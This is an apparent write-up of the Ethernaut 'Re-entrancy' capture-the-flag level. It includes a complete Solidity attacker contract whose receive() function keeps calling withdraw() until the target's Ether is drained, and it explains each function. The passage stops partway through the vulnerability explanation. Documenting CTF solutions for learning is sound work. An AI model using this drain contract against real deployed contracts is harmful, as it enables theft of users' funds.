# Ethernaut Challenge 10 — Re-entrancy

**Difficulty:** Unknown  
**Platform:** Ethernaut

## Objective

The objective of this challenge is to exploit a re-entrancy vulnerability in the contract and drain its Ether balance.

## What Was Provided?

The challenge provides a contract that allows users to donate Ether and withdraw their deposited balance.

The vulnerability is that the contract makes an external Ether transfer before updating the user's balance. This allows a malicious contract to call the withdrawal function again before the original withdrawal has finished.

## Approach

### 1. Understanding the Attack

I created an attacker contract that interacts with the Ethernaut Re-entrance contract through an interface.

### 2. Attacker Contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.12;

interface re {
    function donate(address _to) external payable;
    function withdraw(uint _amount) external;
    function balanceOf(address _who) external view returns (uint256 balance); 
}

contract reentrance {
    re public r;
    uint256 amount = 0.0011 ether;

    constructor(address _addr) {
        r = re(_addr);
    }

    function withdraw1() external {
        r.withdraw(amount);
    }

    function d(address x) public payable {
        r.donate{value: msg.value}(x);
    }

    receive() external payable {
        if (address(r).balance > 0) {
            r.withdraw(
                address(r).balance < amount
                    ? address(r).balance
                    : amount
            );
        }
    }
}
```

### 3. Understanding the Functions

**Constructor**

The constructor receives the address of the Ethernaut Re-entrance contract and stores it in `r`.

**d(address x)**

This function forwards the Ether sent to it to the target contract using `donate()`.

The address passed as `x` is the address that receives the donation credit. For this attack, it should be the attack contract's address.

**withdraw1()**

This function starts the withdrawal process by calling the target contract's `withdraw()` function with `0.0011 ether`.

**receive()**

This is the important part of the attack.

Whenever the attacker contract receives Ether, its `receive()` function gets triggered.

Inside it, I check whether the target contract still has an Ether balance. If it does, I call `withdraw()` again.

The amount requested is the smaller of:
- `0.0011 ether`
- The target contract's remaining Ether balance

This allows the attacker contract to repeatedly call the withdrawal function.

### 4. Understanding the Re-entrancy Vulnerability

The vulnerability occurs because the target contract sends Ether before updating the user's recorded balance
